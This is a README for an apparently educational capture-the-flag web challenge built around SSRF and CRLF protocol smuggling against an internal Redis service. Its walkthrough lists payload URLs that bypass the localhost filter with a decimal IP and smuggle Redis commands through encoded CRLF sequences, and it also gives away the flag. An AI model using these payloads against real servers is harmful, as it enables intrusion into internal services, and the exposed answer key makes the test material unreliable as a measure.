# 🛸 Rick's Interdimensional Radio - SSRF + CRLF Challenge

## 📋 Challenge Information

| Field | Value |
|-------|-------|
| **Difficulty** | HARD |
| **Category** | Web - SSRF + Protocol Smuggling |
| **Points** | 400-500 (suggested) |
| **Flag** | `CTF{pr0t0c0l_smuggl1ng_1s_wubba_lubba_dub_dub}` |

---

## 🚀 Quick Start

```bash
docker build -t ricks-radio .
docker run -d -p 5000:5000 --name ricks-radio ricks-radio
```

Access: **http://localhost:5000**

---

## 📖 Challenge Scenario

> *Welcome to Rick's Interdimensional Radio! Paste any MP3 URL and we'll securely proxy it for you. Your IP stays hidden!*
>
> *"Don't even try accessing localhost, Morty. I've blocked 127.0.0.1 and all that boring stuff."*

---

## 🎯 Vulnerability Chain

### 1. Weak Localhost Filtering
The server blocks:
- `localhost`
- `127.0.0.1`
- `0.0.0.0`

**Bypass:** Use decimal IP representation:
- `2130706433` = 127.0.0.1 in decimal
- DNS rebinding: `127.0.0.1.nip.io`

### 2. Protocol Smuggling (CRLF Injection)
Redis runs on `localhost:6379` with the flag stored.
- HTTP requests to Redis fail (protocol mismatch)
- But CRLF (`%0d%0a`) in URL allows injecting Redis commands

---

## 🎮 Solution Walkthrough

### Step 1: Find the Internal Service
Check `/api/status`:
```json
{
  "internal_services": [
    "Redis (localhost:6379) - BLOCKED"
  ]
}
```

### Step 2: Bypass IP Filter
Try: `http://127.0.0.1:6379` → BLOCKED

**Bypass with decimal IP:**
```
http://2130706433:6379
```

### Step 3: Protocol Smuggling
Direct HTTP to Redis fails. Use CRLF to inject Redis commands:

```
http://2130706433:6379/%0d%0aKEYS%20*%0d%0a
```

See Redis keys including `flag`.

### Step 4: Get the Flag
```
http://2130706433:6379/%0d%0aGET%20flag%0d%0a
```

**Flag:** `CTF{pr0t0c0l_smuggl1ng_1s_wubba_lubba_dub_dub}`

---

## 📚 Learning Objectives

1. **SSRF (Server-Side Request Forgery)** - Making the server request internal resources
2. **IP Filter Bypasses** - Alternative IP representations (decimal, octal, IPv6)
3. **Protocol Smuggling** - Exploiting protocol mismatches
4. **CRLF Injection** - Injecting newlines to break protocol boundaries

---

## 🗂️ File Structure

```
HARD/1/
├── app.py              # Flask server with SSRF vulnerability
├── requirements.txt    # Python dependencies
├── Dockerfile          # Container with Redis + Flask
├── README.md           # This file
└── static/
    ├── index.html      # Rick & Morty themed UI
    ├── style.css       # Portal green aesthetic
    └── script.js       # Frontend logic
```

---

## 🏷️ Tags

`web` `ssrf` `crlf` `redis` `protocol-smuggling` `hard`
